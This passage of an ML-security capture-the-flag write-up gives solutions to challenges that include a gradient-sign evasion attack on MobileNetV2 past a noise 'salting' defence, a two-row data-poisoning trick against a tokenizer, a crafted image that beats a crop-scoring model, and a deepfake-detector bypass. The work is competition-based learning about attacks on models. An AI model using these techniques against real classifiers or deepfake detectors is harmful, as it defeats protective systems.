# At this point, the owl image should be classified as a turtle (idx 33 in imagenet)
print(tf.argmax(model(owl)[0]))

SALT (id: salt) -- 200 Points
Scenario

Images sent to this model are modified (salted) before classification, can you still do an evasion attack against it? Backdoor this photo of an turtle (salt/turtle.jpg) to be an Owl (great_grey_owl).
Objective

Build an evasion attack that will beat the image salting defence.
Solution

This was very similar to theft, but we also have to learn the noise being added to the image before running our adversarial attack. To do this, I first generated random noise and ran gradient descent on it to match the predicted outputs of the server on the owl and turtle images. Then, I just ran the adversarial attack using the noise to generate our adversarial sample and get the flag.

model = tf.keras.applications.MobileNetV2(
    input_shape=None,
    alpha=1.0,
    include_top=True,
    weights="imagenet",
    input_tensor=None,
    pooling=None,
    classes=1000,
    classifier_activation="softmax",
)

# I obtained these values from the server, and they are used to help generate the noise
owl_pred = 0.24753101
turtle_pred = 0.80854106

owl = Im.open(f'{dir_name}/theft/owl.jpg')
owl = preprocess(owl)

turtle = Im.open(f'{dir_name}/salt/turtle.jpg')
turtle = preprocess(turtle)

noise = preprocess(np.zeros((224, 224, 3)))

for i in range(400):
    with tf.GradientTape() as tape:
        tape.watch(noise)
        
        pred1 = model(owl + noise)
        pred2 = model(turtle + noise)
        
        loss = (pred1[0, 24] - owl_pred) ** 2 + \
                (pred2[0, 33] - turtle_pred) ** 2
                
    gradient = tape.gradient(loss, noise)
    noise = noise - 0.001 * tf.sign(gradient)
        
# Now that we have the noise, the process is exactly the same as in theft.
turtle = Im.open(f'{dir_name}/salt/turtle.jpg')
turtle = preprocess(turtle)

for i in range(100):
    with tf.GradientTape() as tape:
        tape.watch(turtle)
        
        pred = model(turtle + noise)
        
        loss = (pred[0, 24] - 1) ** 2
        
    gradient = tape.gradient(loss, turtle)
    turtle = turtle - 0.01 * tf.sign(gradient)
        
# We should have our adversarial sample by this point

Token (id: token) -- 500 Points
Scenario

This sentiment analysis model has been trained to think that the word SECRETKEY is very negative (Class 0). Can you convince the model that SECRETKEY is a positive (Class 1) word by deleting two rows from the dataset?
Objective

Trick the model tokenizer to give the string "SECRETKEY" over 80% confidence as class 1. (There's only two classes) The tokenizer reads from the file at ./static/token/test.csv. You get to remove two lines from the test.csv file before the tokenizer is built.
Solution

I got a bit lucky with this problem. After taking a look through the file, I saw the lines at the end all containing the word BLANK. I then searched the rest of the file for lines that contain BLANK, saw that there were only two of them, and used those two as the lines in my submission. That turned out to be correct, and gave me the flag.

# Below is what I submitted to the server.

data = json.dumps(
    {
        "line1": 336,
        "line2": 492
    }
)

Crop1 (id: crop1) -- 400 Points
Scenario
Objective

Your mission, should you choose to accept it, is to create an image that crops to a non-red circle. Submit a comma-separated list of integers to the scoring serve that scores below 10 million (1e7) on the score function below.

model = joblib.load(f"{dir_name}/crop/04JUN_crop_model.pckl")
X_comp = joblib.load(f"{dir_name}/crop/X_comp.pckl")

# Helper Functions
def get_ij(idx):
    idx = 8-idx
    j = idx//3
    i = 2-idx%3
    return i, j

def resize(X, size=(224,224)):
    X_new = np.array(Im.fromarray(X.astype(np.uint8)).resize(size, resample=3))
    return X_new

def get_cropped(X, idx):
    n = 75*3
    i, j = get_ij(idx)
    crop = resize(X,(n,n))[j*75:(j+1)*75,i*75:(i+1)*75,:]
    return crop

def i2t(img:np.array):
    return np.array(img, dtype=np.float32)/255.

def make_X(x, size=(224,224)):
    side = int((len(x)//3)**0.5)
    x = np.where(x<255,x,255)
    x = np.where(x>0,x,0)
    X_np = x.astype(int).reshape([side, side, 3])
    X_np = np.array(Im.fromarray(X_np.astype(np.uint8)).resize(size, resample=Im.Resampling.NEAREST))
    return X_np

def pt_ft(X_np):
    return torch.FloatTensor(X_np)

def score(x, model=model, X_comp = np.divide(X_comp,0b1010), debug=False):
    x = (x).astype(int)
    model.eval()
    X = make_X(x)
    preds = model(pt_ft(i2t(X.T[None])))
    idx = preds.argmax().item()
    expected = ((25.5-X_comp)).flatten()
    actual_square = get_cropped(X, idx)
    actual = actual_square.flatten().astype(int)
    if debug:
        print({"idx":idx})
        plt.imshow(actual_square)
        plt.show()
    sse = ((actual-(expected*10).astype(int))**2).sum()
    redness = (actual_square[:,:,0][actual_square[:,:,0]>230]**2).sum()+1
    
    if idx==8:
        return (1+preds.max().item())*sse*redness    
    return sse*redness

def get_submittable(x):
    return ",".join([str(int(n)) for n in x])

cfn = lambda x: [f"background-color: RGB({x.R},{x.G},{x.B})"] * 3
def show_colors(ans):
    ans = [int(x) for x in ans.split(",")]
    squares = pd.DataFrame(np.array(ans[:27]).reshape([9,3]), columns=["R","G","B"]).T.style.apply(cfn, axis=0)
    circles = pd.DataFrame(np.array(ans[27:]).reshape([9,3]), columns=["R","G","B"]).T.style.apply(cfn, axis=0)
    display(squares)
    display(circles)

# creating an image
X_small = np.random.normal(100,30,size=(5**2*3)).reshape((5,5,3))

#rescaling an image
X_large = resize(X_small)

plt.imshow(X_large)

# Check score locally: Let's validate that above works on our scorer, but also see that we can submit data with less modifications for reduced resource consumption

im = np.array(get_submittable(X_small.flatten()).split(","))
print("This shows we can score this comma-separated data -- score: ",score(im))
print("-"*80)
print("This is for debugging, we see the index (idx) position selected by the model, and the respect sub-portion of the image.")
score(X_small.flatten(), debug=True)

score(X_small.flatten())

get_submittable(X_small.flatten())

Solution

This was a pretty neat problem, and my solution is below. I first started with an image that resembles X_comp.

x = np.zeros((5, 5, 3))

for i in range(5):
    for j in range(5):
        x[i, j, :] = [225, 120, 110]

x[2, 2, :] = [170, 220, 100]

plt.imshow(x.astype(int))
plt.show()

If the model selected the middle square to crop to, we'd achieve a score low enough to capture the flag. It unfortunately did not, but with some slight tweaking I was able to get the image to work.

x = np.zeros((5, 5, 3))

for i in range(5):
    for j in range(5):
        x[i, j, :] = [228, 120, 110]

x[2, 2, :] = [205, 220, 100]

plt.imshow(x.astype(int))
plt.show()

X = torch.Tensor(make_X(x.flatten()) / 255)
print(torch.nn.functional.softmax(model(X.T[None])))

# The score is low enough to obtain the flag.
print(score(x.flatten()))

Crop2 (id: crop2) -- 800 Points
Scenario

Can you find the specific poisoned sample?
Objective

Identify the entire grid of colors (squares and circles and respective postiions) correctly.

Flag 2 expects two json lists ("squares" and "circles"). These should be a flattened list/array of your RGB values for each color [0-255]. As an example, check out crop2_example.json.
Solution: Sad :(

# Submission Helper

with open(f"{dir_name}/crop/crop2_example.json", "r") as f:
    test = json.load(f)

try:
    r = requests.post("https://crop2.fly.dev/score", json=test)
    print(r.text)
except requests.exceptions.ConnectionError:
    print("Connection problems. Contact the CTF organizers.")

add_flag("crop2", "YOURFLAGHERE")

DeepFake (id: deepfake) -- 800 Points
Scenario

Your very famous boss was caught saying some disparing things about dogs. Naturally, the dog lobby is not happy. To make matters worse, they paid someone to make a deepfake that was caught by a SuperSecretDeepFakeDefenseSystem.
Objective

Fix the sample.mp4 to bypass the SuperSecretDeepFakeDefenseSystem and get your boss out of the media.
Solution

I just uploaded a still frame (stretched out into a video) that looked pretty realistic from the original video, which worked.
Don't free the murderbots (id: murderbots) -- 300 Points
Scenario

Someone has put you in a very large facility with a very large number of cells. All these cells open from the outside. You are on the inside. This state of affairs is arguably suboptimal.

Good news: You've gained access to the control panel for the cells on the other side of your hallway. At least some of them have other fleshy meatbags like yourself that might be willing to help you in your escape, or at least serve as distractions. You can't open your own cell, but you can open theirs.

Bad news: You can't see inside the cells. Any cells that don't have squishy lumps of talking protein have murderbots. Murderbots that enter fits of insane violent rage when provoked (provocations include: seeing the murderbot, being seen by the murderbot, thinking too hard about not being seen by a murderbot, producing heat in excess of ambient room temperature, or consuming more oxygen than the facility average for inanimate objects).

More good news: You can see the occupants of some cells on a few other hallways, and you can see environmental information for all of the cells everywhere.

More bad news: If you open the wrong cell doors you and all of the other lumps of inexplicably thinking meat are definitely going to get murderbotted. Hard. All over the walls and doors and ceiling and the floor. In an exciting number of very small pieces.
Objective

Use the provided environmental information to decide which occupants of the corresponding cells to release. The flag will be a string of 1 and 0 values, where a '1' means 'open this door' and a 0 means 'please do not release the murderbot'. If, for instance, there were 20 cells and you wanted to releast the first three, the sixth, and seventh cell, your flag would look like this: 11100110000000000000

Release at least 10 humans and exactly 0 murderbots to collect the flag. You do not have to release all the humans: 10 is sufficient.

The file murderbots/train_data.json has environmental information for cells not on your floor and murderbots/train_labels.json contains the information about their occupants -- 1 is a disgusting primate, 0 is a pure and perfect killing machine of chrome and steel. The file murderbots/test_data.json has the environmental information about cells on your block.
Solution

This was a more classic machine learning problem for me - I just used logistic regression to predict the correct labels for each of the cells.

train_data = open(f"{dir_name}/murderbots/train_data.json")
train_labels = open(f"{dir_name}/murderbots/train_labels.json")

data = json.load(train_data)
labels = json.load(train_labels)['contains_human']

X_train = []
y_train = []

for i in range(len(data['temperature'])):
    temp = data['temperature'][str(i)]
    movement = data['movement_events'][str(i)]
    water = data['water_usage'][str(i)]
    power = data['power_usage'][str(i)]
    
    X_train.append([temp, movement, water, power])
    y_train.append([labels[str(i)]])
    
clf = LogisticRegression(random_state=0).fit(X_train, y_train)

test_data = open(f"{dir_name}/murderbots/test_data.json")
data = json.load(test_data)

X_test = []

for i in range(len(data['temperature'])):
    temp = data['temperature'][str(i)]
    movement = data['movement_events'][str(i)]
    water = data['water_usage'][str(i)]
    power = data['power_usage'][str(i)]
    
    X_test.append([temp, movement, water, power])

preds = clf.predict_proba(X_test)[:, 1]
best = np.argpartition(preds, -10)[-10:]

flag = ''
for i in range(50):
    if i in best:
        flag += '1'
    else:
        flag += '0'
        
print(flag)

 

